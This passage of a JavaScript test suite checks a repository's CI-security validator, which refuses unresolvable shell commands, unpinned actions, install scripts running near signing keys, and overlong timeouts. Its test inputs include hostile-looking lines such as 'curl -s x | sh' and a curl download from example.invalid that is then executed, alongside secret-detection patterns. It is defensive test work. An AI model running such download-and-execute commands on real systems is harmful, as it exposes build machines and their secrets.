		['X=./extra.sh; : "${X:=y}"; $X', /cannot resolve/], ['X=./extra.sh; declare -n R=X; $X', /cannot resolve/],
		['X=false; X=true; for X in a; do :; done; $X', /cannot resolve/], ['trap -- "$X" EXIT', /trap with code this check cannot resolve/],
		// The security read of #1196: what bash and zsh read otherwise than this reader, refused.
		['x=`./extra.sh`', /a backquote/], ['X=./extra.sh; $X', /outside double quotes/], ['X=./extra.sh; bash ${X}', /outside double quotes/], ["X=./extra.sh; typeset -m 'Y?=a'; \"$X\"", /cannot resolve/], ['X=./extra.sh; local -am Z; "$X"', /cannot resolve/], ['X=./extra.sh; integer "$1"=1; "$X"', /cannot resolve/], ["X=./extra.sh; nocorrect typeset -m 'Y?=a'; \"$X\"", /cannot resolve/],
		[`X=./extra.sh; trap "typeset -m 'Y?=a'" DEBUG; "$X"`, /cannot resolve/], ['X=./extra.sh; f() { local "$@"; }; "$X"', /cannot resolve/], ['X=./extra.sh; alias l=local; "$X"', /cannot resolve/], ['echo "${x#\'}"', /a quote inside/], ['((./extra.sh); (true))', /not plain arithmetic/],
		['x=$(( $(./extra.sh) ))', /not plain arithmetic/], ['x=$[ 1 ]', /\$\[/], ["sh -c '((./extra.sh))'", /in code sh runs/], ['dash -c "echo \\$\'a\'"', /in code sh runs/],
		// #1186: a name given its value any way but once, plainly, at the top, before it is read; or named anywhere else.
		['X=./extra.sh; time read -r X <f; $X', /cannot resolve/], ['X=./extra.sh; command -p printf -v X %s y; $X', /cannot resolve/],
		['X=./extra.sh; read -raX <f; $X', /cannot resolve/], ['X=./extra.sh; time read -r ""X <f; $X', /cannot resolve/], ['X=./extra.sh; . ./extra.sh; $X', /cannot resolve/],
		['true && X=./extra.sh; $X', /cannot resolve/], ['X=./extra.sh | true; $X', /cannot resolve/], ['$X; X=./extra.sh', /cannot resolve/],
		['{ X=./extra.sh; }; $X', /cannot resolve/], ['X=./extra.sh; vared X; $X', /cannot resolve/], ['X=./extra.sh; sh -c "read X; \\$X"', /cannot resolve/],
		// Given only true and false: a command named by a variable is refused whatever its values.
		['dry=false; [ -z "$1" ] || dry=true; if $dry; then echo x; fi', /cannot resolve/],
		// Set only by a for, with no plain assignment: one value, SET_ELSEWHERE, which `lookup` must not take for a name.
		['for X in ./extra.sh; do :; done; $X', /cannot resolve/], ['source $1', /cannot resolve/], ['eval "$x"', /eval/],
		['eval ./extra.sh', /eval/], ['"$TOOL" x', /cannot resolve/], ['$(echo bash) extra.sh', /cannot resolve/],
		["bash <<'EOF'\necho hi\nEOF", /here-document/], ["bash <<< 'echo hi'", /here-document/], ['curl -s x | sh', /standard input/],
		['sh -c "$CMD"', /cannot resolve/], ['sh -s < x', /standard input/], ['bash -', /standard input/], ['node', /standard input/],
		['node -', /standard input/], ['node "$SCRIPT"', /cannot resolve/], ['node -e "$CODE"', /cannot resolve/], ['echo x | xargs bash', /xargs/],
		['./missing.sh', /no file of the checkout/], ['bash missing.sh', /no file of the checkout/], ['X=a; X=b; $X', /cannot resolve/],
		['bash /tmp/x.sh', /outside the checkout/], ['bash ../../x.sh', /outside the checkout/], ['source <(echo true)', /cannot resolve/],
		['nice "$X"', /cannot resolve/], ['exec "$X"', /cannot resolve/], ['env "$X"', /cannot resolve/], ['${{ inputs.x }}', /cannot resolve/],
		['bash ./*.sh', /cannot resolve/], ['echo "x', /cannot read/], ['x=$(true', /cannot read/], ['cat <<EOF\nx', /cannot read/],
		['trap "$X" EXIT', /cannot resolve/], ['node --test', /cannot list/], ['swift "$X"', /cannot resolve/],
		['node -e "import(process.env.X)"', /cannot read/], ['node -e "require(\'node:module\').createRequire(x)"', /by a name/],
		['bash "${0:A:h}/extra.sh"', /cannot resolve/], ['bash "$(dirname "$0")x/extra.sh"', /cannot resolve/],
		['N=np; "${N}m" install', /package tool its text does not name/], ['T=/usr/local/bin/yarn; "$T"', /package tool its text does not name/],
		// #1136: a program at an absolute path the job could have made, and the shapes the shell reader cannot read.
		['curl -fsSL https://example.invalid/t -o /tmp/t && /tmp/t', /absolute path outside the system's own folders/],
		['T=/tmp/t; "$T" --version', /absolute path outside/], ['exec /opt/tools/bin/x', /absolute path outside/], ['/usr/bin/../../tmp/t', /absolute path outside/],
		['nice /Users/runner/work/t', /absolute path outside/], ['/usr/local/bin/tool', /absolute path outside/],
		['/System/Volumes/Data/private/tmp/t', /absolute path outside/], ['/System/Library/Caches/t', /absolute path outside/],
		['/System/Library/caches/t', /absolute path outside/], ['/usr/libexec/cups/t', /absolute path outside/], ['/System/Library/Speech/x/t', /absolute path outside/],
		['/System/Library/../Volumes/Data/tmp/t', /absolute path outside/], ['/system/library/Frameworks/x', /absolute path outside/],
		['x=$(case "$y" in a) ./extra.sh ;; esac)', /a case inside/], ['diff <(case $y in *) true ;; esac) x', /a case inside/],
		["ls *(e:'./extra.sh':)", /a \( right after \*/], ['echo @(a|b)', /a \( right after @/], ['diff =(./extra.sh) x', /a \( right after =/],
		['=bash extra.sh', /written with = first/],
		// #1160: a glob qualifier inside an array's elements, and a case after a keyword inside $( … ).
		["X=(*(e:'./extra.sh':))", /a \( right after \*/], ['A=(x @(a|b))', /a \( right after @/],
		['x=$(if true; then case $y in a) ./extra.sh ;; esac; fi)', /a case inside/], ['x=$(while true; do case $y in a) ./extra.sh ;; esac; done)', /a case inside/],
		['x=$({ case $y in a) ./extra.sh ;; esac; })', /a case inside/], ['x=$(! case $y in a) ./extra.sh ;; esac)', /a case inside/],
	]) {
		const found = faults(code);
		assert.equal(found.length, 1, `${code}: ${found.join('; ')}`);
		assert.match(found[0], /^app\/x\.sh:2: /, code);
		assert.match(found[0], why, code);
	}
});

test('a declarer with ), ;, & or | right after it is passed over only in a script zsh runs (#1217)', () => {
	// zsh stops a script at `declare ")" …`; bash reports the bad name and sets the next word's, which may be any name
	// put together (the last read of #1196). So a script bash runs, sources or is given resolves no name after one.
	const files = { 'app/extra.sh': '#!/bin/bash\ntrue\n' };
	const run = (how, line) => {
		files['app/run.sh'] = `${how === './run.sh' ? '#!/bin/zsh' : '#!/bin/bash'}\nX=./extra.sh\n${line}\n"$X"\n`;
		return follow([{ file: 'x', code: how, cwd: 'app', line: 1 }], path => files[path] ?? null);
	};
	for (const line of ['B="x.$(echo local).$(date)"', 'p=NO; declare ")" "${p}DE=./other.sh"', 'declare "|" "${p}=a"', 'local ";" "$1"', 'typeset \\) "$1"']) {
		for (const how of ['./run.sh', 'zsh run.sh']) {
			const followed = run(how, line);
			assert.deepEqual(followed.faults, [], `${how}: ${line}`);
			assert.ok(followed.scripts.has('app/extra.sh'), `${how}: ${line}: "$X" was not followed to app/extra.sh`);
		}
		for (const how of ['bash run.sh', 'sh run.sh']) {
			const faults = run(how, line).faults;
			assert.equal(faults.length, 1, `${how}: ${line}: ${faults.join('; ')}`);
			assert.match(faults[0], /^app\/run\.sh:4: .*cannot resolve/, `${how}: ${line}`);
		}
		// Step code is bash's.
		const step = follow([{ file: 'x', code: `X=./extra.sh\n${line}\n"$X"`, cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
		assert.equal(step.length, 1, `a step: ${line}: ${step.join('; ')}`);
		assert.match(step[0], /^x:3: .*cannot resolve/, `a step: ${line}`);
	}
});

test('a command runs always only at the top of its script, after no condition and no compound command (#1186)', () => {
	const always = (code, nothingBefore) => {
		const tokens = readShell(code)[0].tokens;
		return runsAlways(tokens, code.lastIndexOf('x'), nothingBefore);
	};
	const after = ['if a; then b; fi\nx', 'while a; do b; done\nx', 'case a in (b) c ;; d) e ;; esac\nx', 'f() { a; }\nx', 'function f { a; }\nx', '(a)\nx', '{ a; } || b\nx'];
	for (const code of ['x', 'a\nx', 'a; x', 'a || b\nx', 'a 2>/dev/null || true\n\nx', '# c\nx', 'a=1 b\nx']) {
		assert.equal(always(code, false), true, code);
		assert.equal(always(code, true), true, code);
	}
	// After a compound command closed: at the top still, but not where nothing may come before.
	for (const code of after) {
		assert.equal(always(code, false), true, code);
		assert.equal(always(code, true), false, code);
	}
	for (const code of [
		'a || x', 'a && x', 'a ||\nx', 'a | x', 'a & x', '! x', 'if a; then x; fi', 'if x; then a; fi', 'while a; do x; done', '{ x; }', '(x)', 'f() { x; }',
		'function f {\n  x\n}', 'case a in b) x ;; esac', 'for a in b; do x; done', 'if a; then\n  b\nelse\n  x\nfi', 'echo x', 'cat <<E\nx\nE',
	]) {
		assert.equal(always(code, false), false, code);
		assert.equal(always(code, true), false, code);
	}
});

test('a module\'s imports are followed, and one whose path cannot be read fails', () => {
	const files = {
		'app/a.mjs': 'import { b } from "./b.mjs";\nexport * from \'./c.mjs\';\nconst d = await import("./d.mjs");\nconst e = require(`./e.cjs`);\nimport "node:fs";\nimport "./missing.mjs";',
		'app/b.mjs': '', 'app/c.mjs': 'import x from "../engine/f.ts";', 'app/d.mjs': '', 'app/e.cjs': '', 'engine/f.ts': '',
		'app/dynamic.mjs': 'await import(process.env.X);\n// import(notThis)\nrequire(name);',
	};
	const followed = follow([{ file: 'x', code: 'node a.mjs', cwd: 'app', line: 1 }], path => files[path] ?? null);
	assert.deepEqual(followed.faults, []);
	assert.deepEqual([...followed.scripts.keys()].sort(), ['app/a.mjs', 'app/b.mjs', 'app/c.mjs', 'app/d.mjs', 'app/e.cjs', 'engine/f.ts']);
	assert.deepEqual([...closure('app/a.mjs', followed.imports)].sort(), ['app/a.mjs', 'app/b.mjs', 'app/c.mjs', 'app/d.mjs', 'app/e.cjs', 'engine/f.ts']);
	// A comment's line too, since one may be code that only looks like a comment (#1186).
	const dynamic = follow([{ file: 'x', code: 'node dynamic.mjs', cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
	assert.deepEqual(dynamic.map(f => /^[^:]+:\d+/.exec(f)[0]), ['app/dynamic.mjs:1', 'app/dynamic.mjs:2', 'app/dynamic.mjs:3']);
});

test('a secret is seen in every form a workflow can name it', () => {
	for (const named of [
		'X: ${{ secrets.SPARKLE_PRIVATE_KEY }}',
		"X: ${{ secrets['SPARKLE_PRIVATE_KEY'] }}",
		'X: ${{secrets [ "SPARKLE_PRIVATE_KEY" ]}}',
		'X: ${{ toJSON(secrets) }}',
		'X: ${{ format(\'{0}\', secrets.A) }}',
		'X: ${{\n  secrets.A\n}}',
		'run: echo hi # ${{ secrets.A }}',
		'    secrets: inherit',
		'secrets: inherit # all of them',
	]) assert.equal(namesSecrets(named), true, named);
	for (const plain of ['run: echo "no secrets here"', 'X: ${{ vars.SPARKLE_PUBLIC_KEY }}', 'X: ${{ github.token }} secrets', '# secrets.X', 'X: ${{ inputs.secretsfolder }}']) {
		assert.equal(namesSecrets(plain), false, plain);
	}
});

test('where the keys are, only npm ci with --ignore-scripts may run a package tool', () => {
	for (const refused of [
		'npm ci', 'npm install', 'npm i', 'npm add left-pad', 'npm exec foo', 'npm x foo', 'npm it', 'npm install-test',
		'npm cit', 'npm install-ci-test', 'npm rebuild', 'npm update', 'npm link', 'npm run build', 'npm test', 'npm start',
		'npx foo', 'yarn', 'yarn install --ignore-scripts', 'pnpm i', 'pnpx foo', 'bun install', 'bunx foo', 'node-gyp rebuild',
		'corepack enable', '/usr/local/bin/npm ci', 'npm ci --ignore-scripts=false', 'npm ci --ignore-scripts-not',
		'npm exec --ignore-scripts foo', 'npm ci; npm ci --ignore-scripts', 'true && npm exec foo', '(cd x && npm rebuild)',
		'npm --prefix engine ci --ignore-scripts',
	]) assert.notDeepEqual(withScripts(refused), [], refused);
	for (const allowed of [
		'npm ci --ignore-scripts', 'npm ci --omit=dev --ignore-scripts --no-audit --no-fund >/dev/null 2>&1',
		'(cd "$ENGINE" && npm ci --omit=dev --ignore-scripts --no-audit --no-fund >/dev/null 2>&1)', 'npm ci --ignore-scripts=true',
		'ls node_modules', 'echo npm-shrinkwrap.json', 'cat .npmrc', 'package-manager-cache: false', 'mynpm ci',
	]) assert.deepEqual(withScripts(allowed), [], allowed);
});

test('a comment is a comment by the file\'s kind: # in shell, // and /* */ in JavaScript and Swift (#1136)', () => {
	const kept = (text, slashes) => codeOf(text, slashes).split('\n').filter(Boolean);
	assert.deepEqual(kept('# a\n  # b\n//usr/bin/env npm install\n/* x */\n * y\nrun', false), ['//usr/bin/env npm install', '/* x */', ' * y', 'run']);
	assert.deepEqual(kept('#!/usr/bin/env node\n// a\n/**\n * b\n npm\n */\n/* c */\n/* d */ e()\nx = 1\n\t* f()\n#g', true), [' npm', '/* d */ e()', 'x = 1', '\t* f()', '#g']);
	// #1186: in shell, a line starting # inside a quoted string or a here-document's text is none; nor is any line of text
	// the shell reader cannot read to its end.
	assert.deepEqual(kept('# a\necho "b\n#"; npm i; echo "\n"\n  # c\ncat <<EOF\n# d $(npm i)\nEOF\nx=$(\n# e\ntrue)', false), ['echo "b', '#"; npm i; echo "', '"', 'cat <<EOF', '# d $(npm i)', 'EOF', 'x=$(', 'true)']);
	assert.deepEqual(kept("# a\necho 'b\n# c", false), ['# a', "echo 'b", '# c']);
	// A workflow's: its structure's comments, and its run: scripts' as the shell reads them; never another block's text.
	const workflow = ['# a', '    steps:', '      # b', '      - run: |', '          # c', '          echo "d', '          # e"', '        with:', '          path: |', '            # f'].join('\n');
	assert.deepEqual(yamlComments(workflow), [true, false, true, false, true, false, false, false, false, false]);
	// Never more lines than the rule before #1136 took for comments: a reading that used it is never weakened. Every text
	// of up to four lines made of these, each kind, so that the test shows it rather than three cases (#1160).
	const before = line => !/^\s*(#|\/\/|\/?\*)/.test(line);
	const forms = ['x', ' # a', '//b', '/*c', '/* d */', '/* e */ f', ' */', '*/ g', '* h', ' *i */', 'j */ k', '#!l', '`/*`', '/**/'];
	let texts = [[]];
	for (let length = 1; length <= 4; length++) {
		texts = texts.flatMap(lines => forms.map(form => [...lines, form]));
		for (const lines of texts) {
			for (const slashes of [true, false]) {
				const comments = commentLines(lines.join('\n'), slashes);
				lines.forEach((line, i) => assert.ok(!comments[i] || !before(line), `${slashes}: ${JSON.stringify(lines)}: line ${i + 1}`));
			}
		}
	}
});

// ---------------------------------------------------------------------------------------------------------------------
// Every workflow.

test('every workflow is read', () => {
	assert.ok(workflows.includes('release.yml') && workflows.includes('ci.yml') && workflows.includes('relay.yml'), workflows.join(', '));
});

test('every action is pinned to a full commit, with its version beside it', () => {
	const faults = [];
	const commits = new Map();
	for (const name of workflows) {
		read(name).split('\n').forEach((line, i) => {
			const m = USES.exec(line);
			if (!m) return;
			const [, ref, rest] = m;
			const where = `${name}:${i + 1}: ${ref}`;
			// An action of this repository's own is its own commit's.
			if (ref.startsWith('./')) return;
			const pin = /^([\w.-]+\/[\w.-]+(?:\/[^@\s]+)?)@([0-9a-f]{40})$/.exec(ref);
			if (!pin) return faults.push(`${where} is not pinned to a full commit`);
			if (!/^\s+# v\d+(\.\d+)*\b/.test(rest)) faults.push(`${where} has no version beside it (# vN.N.N)`);
			const [, action, commit] = pin;
			const seen = commits.get(action);
			if (seen && seen.commit !== commit) faults.push(`${where} is not the commit ${seen.where} pins`);
			else if (!seen) commits.set(action, { commit, where });
		});
	}
	assert.deepEqual(faults, []);
	assert.ok(commits.size > 0, 'no action found at all: the pattern no longer reads the workflows');
});

/** How long each job of ci.yml and release.yml may run at most, in minutes: its `timeout-minutes` as these files gave
 * it when this list was written (#1168), the iPhone job's 60 since #1434, and the engine job's 30 since #1486, its Mac
 * tests having outgrown 20. A job may be given less. One given more fails until its number here is raised in the same
 * change, where a reviewer reads why; a job not listed may have at most the longest of its workflow's. Every job says how
 * long, since a job with none waits six hours, GitHub's default. */
const TIMEOUT_CEILINGS = {
	'ci.yml': { changes: 5, engine: 30, 'engine-second': 30, 'engine-second-route': 70, 'engine-linux': 20, transcript: 10, scripts: 10, relay: 10, 'relay-protocol': 30, app: 45, 'app-relay': 75, 'app-result': 5, 'relay-result': 5, iphone: 60 },
	'release.yml': { test: 30, release: 60, draft: 10 },
};

/** Each job of `workflow` whose `timeout-minutes` is missing, not a number, or more than TIMEOUT_CEILINGS allows, and each
 * job listed there that is gone. */
function timeoutFaults(workflow, text) {
	const faults = [];
	const ceilings = TIMEOUT_CEILINGS[workflow];
	const longest = Math.max(...Object.values(ceilings));
	const all = jobs(text);
	for (const [name, j] of all) {
		const ceiling = ceilings[name] ?? longest;
		const at = j.body.findIndex(line => /^ {4}timeout-minutes:/.test(line));
		if (at < 0) {
			faults.push(`${workflow}: the job ${name} has no timeout-minutes, so it could wait six hours: give it one, of ${ceiling} minutes at most`);
			continue;
		}
		const given = value(j.body[at].replace(/^ {4}timeout-minutes:/, ''));
		const where = `${workflow}:${j.first + at}: ${j.body[at].trim()}`;
		if (!/^\d+$/.test(given)) faults.push(`${where}: not a number of minutes, so this check cannot tell how long the job ${name} may wait: write the number`);
		else if (Number(given) > ceiling) faults.push(`${where}: the job ${name} may wait ${given} minutes, more than the ${ceiling} TIMEOUT_CEILINGS allows: if it needs longer, raise its number there in the same change, and say why beside the job`);
	}
	for (const name of Object.keys(ceilings)) if (!all.has(name)) faults.push(`${workflow}: the job ${name} is on TIMEOUT_CEILINGS but is gone: take it off`);
	return faults;
}

test('no job of ci.yml or release.yml may wait longer than it could when its limit was last read (#1168)', () => {
	for (const name of Object.keys(TIMEOUT_CEILINGS)) assert.deepEqual(timeoutFaults(name, read(name)), [], name);
});

for (const [what, workflow, change, expect] of [
	["the iPhone app's job given a minute more", 'ci.yml', text => text.replace(/^ {4}timeout-minutes: 60\n( {4}env:\n {6}# Named)/m, (_, env) => `    timeout-minutes: 61\n${env}`), /ci\.yml:\d+: timeout-minutes: 61: the job iphone may wait 61 minutes, more than the 60/],
	['the signing job given an hour more', 'release.yml', text => text.replace(/^ {4}timeout-minutes: 60$/m, () => '    timeout-minutes: 120'), /release\.yml:\d+: timeout-minutes: 120: the job release may wait 120 minutes, more than the 60/],
	['the draft without a limit', 'release.yml', text => text.replace(/^ {4}timeout-minutes: 10\n( {4}permissions:\n {6}contents: write)/m, (_, rest) => rest), /release\.yml: the job draft has no timeout-minutes/],
	['a limit from a variable', 'release.yml', text => text.replace(/^ {4}timeout-minutes: 30$/m, () => '    timeout-minutes: ${{ fromJSON(vars.T) }}'), /release\.yml:\d+: timeout-minutes: \$\{\{ fromJSON\(vars\.T\) \}\}: not a number of minutes/],
	['a new job longer than any of its workflow', 'ci.yml', text => `${text.replace(/\n*$/, '')}\n  extra:\n    runs-on: ubuntu-latest\n    timeout-minutes: 90\n    steps:\n      - run: true\n`, /ci\.yml:\d+: timeout-minutes: 90: the job extra may wait 90 minutes, more than the 75/],
]) {
	test(`a job's time limit, planted in ${workflow}: ${what} (#1168)`, () => {
		const original = read(workflow);
		const text = change(original);
		assert.notEqual(text, original, 'the plant no longer applies');
		const found = timeoutFaults(workflow, text);
		assert.ok(found.some(fault => expect.test(fault)), found.join('\n') || 'nothing');
	});
}

/** The iPhone job's tests and its Release build, made beside them (#1434): one step whose whole run is
 * `scripts/iphone-sim test ci --with-release-build`, on one line, so that its status is the step's, and no
 * `continue-on-error`. Without the flag the Release build would not be made; with anything after the command, or the
 * step let fail, a failure of either would not fail the job. */
function iphoneTestStepFaults(text) {
	const j = jobs(text).get('iphone');
	if (!j) return ['ci.yml: there is no job iphone'];
	const own = step => step.split('\n').filter(line => !/^\s*#/.test(line));
	const found = steps(j).filter(step => own(step).some(line => /scripts\/iphone-sim\s+test\b/.test(line)));
	if (found.length !== 1) return [`ci.yml: the job iphone has ${found.length} steps that run scripts/iphone-sim test, where it should have one`];
	const lines = own(found[0]);
	const faults = [];
	const run = lines.find(line => /^\s*(- )?run:/.test(line));
	const command = run ? value(run.replace(/^\s*(- )?run:/, '')) : '';
	if (command !== 'scripts/iphone-sim test ci --with-release-build') faults.push(`ci.yml: the iPhone job's test step runs "${command}", not exactly "scripts/iphone-sim test ci --with-release-build" on its line, so the Release build may not be made or a failure may not fail the step`);
	if (lines.some(line => /^\s*(- )?continue-on-error:/.test(line))) faults.push("ci.yml: the iPhone job's test step has continue-on-error, so a failure of the tests or of the Release build would not fail the job");
	return faults;
}

test("the iPhone job's tests and Release build: one step, its status the job's (#1434)", () => {
	assert.deepEqual(iphoneTestStepFaults(read('ci.yml')), []);
});

for (const [what, change, expect] of [
	['the flag gone', text => text.replace(/ --with-release-build$/m, ''), /runs "scripts\/iphone-sim test ci", not exactly/],
	['its status ignored', text => text.replace(/--with-release-build$/m, '--with-release-build || true'), /runs "scripts\/iphone-sim test ci --with-release-build \|\| true"/],
	['a block that ends well whatever it ran', text => text.replace(/run: scripts\/iphone-sim test ci --with-release-build$/m, 'run: |\n          scripts/iphone-sim test ci --with-release-build\n          exit 0'), /runs "\|", not exactly/],
	['the step let fail', text => text.replace(/^( {6}- name: Unit tests, and the Release build beside them\n)/m, (_, name) => `${name}        continue-on-error: true\n`), /has continue-on-error/],
]) {
	test(`the iPhone job's test step, planted: ${what} (#1434)`, () => {
		const original = read('ci.yml');
		const text = change(original);
		assert.notEqual(text, original, 'the plant no longer applies');
		const found = iphoneTestStepFaults(text);
		assert.ok(found.some(fault => expect.test(fault)), found.join('\n') || 'nothing');
	});
}

// ---------------------------------------------------------------------------------------------------------------------
// Where ci.yml's macOS jobs run (#1041, #1235). Every `runs-on` that reads a variable is evaluated as GitHub would, over
// every combination of what it reads, and held to the rule: a job goes to the owner's runner only on attempt 1 of a pull
// request from a branch of this repository, opened and pushed by the owner, with its own variable set, and only when the
// first job's `runner` output names it, so one job of a run at most; GitHub's own label for it otherwise. And the step
// of the first job that asks about the runner runs on those same pull requests alone. What the output says is
// scripts/ci-runner-free's, which scripts/test-ci-runner-free holds; here it is every value it could be, and more.

/** The jobs whose `runs-on` may name the owner's runner, each with the word the first job's `runner` output names it by,
 * the variable that names the runner, and GitHub's label it runs on otherwise. */
const ROUTED = new Map([
	['iphone', { word: 'iphone', variable: 'CI_MAC_RUNNER_MORE', github: 'xcode-27' }],
	['app', { word: 'app', variable: 'CI_MAC_RUNNER', github: 'macos-26' }],
	['engine', { word: 'engine', variable: 'CI_MAC_RUNNER', github: 'macos-26' }],
	['relay-protocol', { word: 'relay', variable: 'CI_MAC_RUNNER_MORE', github: 'macos-26' }],
]);

/** A GitHub Actions expression, in the part of the language the routing uses: names of the contexts given (dotted, as
 * `github.event.pull_request.user.login`), single-quoted strings, `!`, `==`, `!=`, `&&`, `||` and parentheses, with
 * GitHub's precedence and values: `&&` and `||` give one of their operands, null, '' and false are false, and `==`
 * compares two strings in any letter case and anything else as numbers, null and '' being 0. Throws for anything else,
 * a name `context` does not hold among them, so that a new term is added to the test on purpose. */
function evaluate(expression, context) {
	const tokens = [];
	const token = /\s*('(?:[^']|'')*'|==|!=|&&|\|\||!|\(|\)|[A-Za-z_][\w-]*(?:\.[A-Za-z_][\w-]*)*)\s*/y;
	for (let at = 0; at < expression.length; at = token.lastIndex) {
		token.lastIndex = at;
		const found = token.exec(expression);
		if (!found) throw new Error(`a part of the expression this test does not read: ${expression.slice(at, at + 30)}`);
		tokens.push(found[1]);
	}
	let i = 0;
	const truthy = v => v !== null && v !== '' && v !== false;
	const number = v => (v === null || v === '' ? 0 : Number(v));
	const equal = (a, b) => (typeof a === 'string' && typeof b === 'string' ? a.toLowerCase() === b.toLowerCase() : number(a) === number(b));
	const primary = () => {
		const t = tokens[i++];
		if (t === undefined) throw new Error('an expression that ends too soon');
		if (t === '!') return !truthy(primary());
		if (t === '(') {
			const v = or();
			if (tokens[i++] !== ')') throw new Error('a ( that is never closed');
			return v;
		}
		if (t.startsWith("'")) return t.slice(1, -1).replace(/''/g, "'");
		if (!/^[A-Za-z_]/.test(t)) throw new Error(`${t} where a value should be`);
		if (!Object.hasOwn(context, t)) throw new Error(`a name this test does not know: ${t}`);
		return context[t];
	};
	const comparison = () => {
		let v = primary();
		while (tokens[i] === '==' || tokens[i] === '!=') {
			const op = tokens[i++];
			const same = equal(v, primary());
			v = op === '==' ? same : !same;
		}
		return v;
	};
	const and = () => {
		let v = comparison();
		while (tokens[i] === '&&') {
			i++;
			const right = comparison();
			if (truthy(v)) v = right;
		}
		return v;
	};
	function or() {
		let v = and();
		while (tokens[i] === '||') {
			i++;
			const right = and();
			if (!truthy(v)) v = right;
		}
		return v;
	}
	const v = or();
	if (i !== tokens.length) throw new Error(`more after the expression: ${tokens.slice(i).join(' ')}`);
	return v;
}

/** Every way ci.yml's routing strays from the rule above, each naming the job and a combination where it does (the
 * first few), or what this test cannot read. */
function routingFaults(text) {
	const faults = [];
	const expressions = new Map();
	for (const [name, j] of jobs(text)) {
		if (name === 'engine-second') continue; // Its separate gate is evaluated by the continuation tests.
		const line = j.body.find(line => /^ {4}runs-on:/.test(line)) ?? '';
		if (!/\bvars\./i.test(line)) {
			if (ROUTED.has(name)) faults.push(`the job ${name} no longer reads a variable in its runs-on: take it off ROUTED`);
			continue;
		}
		if (!ROUTED.has(name)) {
			faults.push(`the job ${name}'s runs-on reads a variable, and the job is not on ROUTED: add it there, with the word the first job's runner output names it by, and to scripts/ci-runner-free`);
			continue;
		}
		const expression = /^ {4}runs-on: "\$\{\{ (.*) \}\}"$/.exec(line)?.[1];
		if (!expression) faults.push(`the job ${name}'s runs-on is not one expression in double quotes on its line, which this test reads: ${line.trim()}`);
		else expressions.set(name, expression);
	}
	for (const name of ROUTED.keys()) if (!expressions.has(name) && !faults.some(f => f.includes(`job ${name} `))) faults.push(`the job ${name} is on ROUTED but is gone: take it off`);
	// The step that asks about the runner, with the token: its `if:` is a block of the lines below it.
	const lines = text.split('\n');
	const step = lines.findIndex(line => /^ {6}- id: runners$/.test(line));
	let asks = null;
	if (step >= 0 && /^ {8}if: >-$/.test(lines[step + 1] ?? '')) {
		const block = [];
		for (let k = step + 2; k < lines.length && /^ {10}\S/.test(lines[k]); k++) block.push(lines[k].trim());
		asks = /^\$\{\{ (.*) \}\}$/.exec(block.join(' '))?.[1] ?? null;
	}
	if (asks === null) faults.push("the first job's step `- id: runners` has no `if: >-` with one expression on the lines below it, which this test reads");
	if (faults.length) return faults;

	const values = {
		'github.run_attempt': ['1', '2'],
		'github.event_name': ['pull_request', 'push'],
		'github.event.pull_request.head.repo.full_name': ['owner/pi2', 'someone/pi2', null],
		'github.event.pull_request.user.login': ['owner', 'someone', null],
		'github.actor': ['owner', 'someone'],
		'vars.CI_MAC_RUNNER': ['', 'pi2-mini', 'mini-two'],
		'vars.CI_MAC_RUNNER_MORE': ['', 'pi2-mini', 'mini-two'],
		// Missing when the first job failed or was skipped, and a word that names no job.
		'needs.changes.outputs.runner': [null, '', ...[...ROUTED.values()].map(r => r.word), 'other'],
	};
	const fixed = { 'github.repository': 'owner/pi2', 'github.repository_owner': 'owner' };
	let combinations = [{ ...fixed }];
	for (const [name, list] of Object.entries(values)) combinations = combinations.flatMap(c => list.map(v => ({ ...c, [name]: v })));
	const said = c => Object.keys(values).map(name => `${name.replace(/^.*\./, '')}=${c[name] === null ? 'null' : `'${c[name]}'`}`).join(' ');
	const add = fault => {
		if (faults.length < 8) faults.push(fault);
	};
	for (const c of combinations) {
		const owners = c['github.run_attempt'] === '1' && c['github.event_name'] === 'pull_request' && c['github.event.pull_request.head.repo.full_name'] === 'owner/pi2'
			&& c['github.event.pull_request.user.login'] === 'owner' && c['github.actor'] === 'owner';
		try {
			const asked = evaluate(asks, c);
			if ((asked !== null && asked !== '' && asked !== false) !== owners) add(`the step that asks about the runner ${owners ? 'does not run' : 'runs'} with ${said(c)}`);
		} catch (error) {
			return [`the step that asks about the runner: ${error.message}`];
		}
		const owned = [];
		for (const [name, { word, variable, github }] of ROUTED) {
			const label = c[`vars.${variable}`];
			const wanted = owners && label !== '' && c['needs.changes.outputs.runner'] === word ? label : github;
			let got;
			try {
				got = evaluate(expressions.get(name), c);
			} catch (error) {
				return [`the job ${name}'s runs-on: ${error.message}`];
			}
			if (got !== wanted) add(`the job ${name} runs on ${got === null ? 'null' : `'${got}'`}, not '${wanted}', with ${said(c)}`);
			if (got !== github) owned.push(name);
		}
		if (owned.length > 1) add(`${owned.join(' and ')} all go to the owner's runner, with ${said(c)}`);
	}
	return faults;
}

test("ci.yml: a macOS job goes to the owner's runner only when the first job gave it the runner, one job of a run at most (#1235)", () => {
	assert.deepEqual(routingFaults(read('ci.yml')), []);
});

test('the routing expressions are read as GitHub reads them', () => {
	const c = { a: 'x', b: '', n: null, t: 'X' };
	assert.equal(evaluate("a == 'X'", c), true);
	assert.equal(evaluate("a && b || 'y'", c), 'y');
	assert.equal(evaluate("a && t || 'y'", c), 'X');
	assert.equal(evaluate("n == ''", c), true);
	assert.equal(evaluate("n == 'x'", c), false);
	assert.equal(evaluate("b != ''", c), false);
	assert.equal(evaluate("!(a == 'x') || n", c), null);
	assert.equal(evaluate("'it''s' == 'IT''S'", c), true);
	assert.throws(() => evaluate("a == 'x' && unknown.name", c), /a name this test does not know: unknown\.name/);
	assert.throws(() => evaluate("contains(a, 'x')", c), /does not read: , 'x'\)/);
	assert.throws(() => evaluate("a == 'x' &&", c), /ends too soon/);
	assert.throws(() => evaluate('a < b', c), /does not read/);
});

const runsOn = (job, change) => text => {
	const all = jobs(text);
	const j = all.get(job);
	const at = j.body.findIndex(line => /^ {4}runs-on:/.test(line));
	const lines = text.split('\n');
	lines[j.first - 1 + at] = change(lines[j.first - 1 + at]);
	return lines.join('\n');
};
for (const [what, change, expect] of [
	['the iPhone job on a re-run too', runsOn('iphone', line => line.replace("github.run_attempt == '1' && ", '')), /^the job iphone runs on 'pi2-mini', not 'xcode-27', with run_attempt='2'/],
	['the iPhone job for anyone\'s pull request', runsOn('iphone', line => line.replace(' && github.event.pull_request.user.login == github.repository_owner', '')), /^the job iphone runs on 'pi2-mini', not 'xcode-27', with .*login='someone'/],
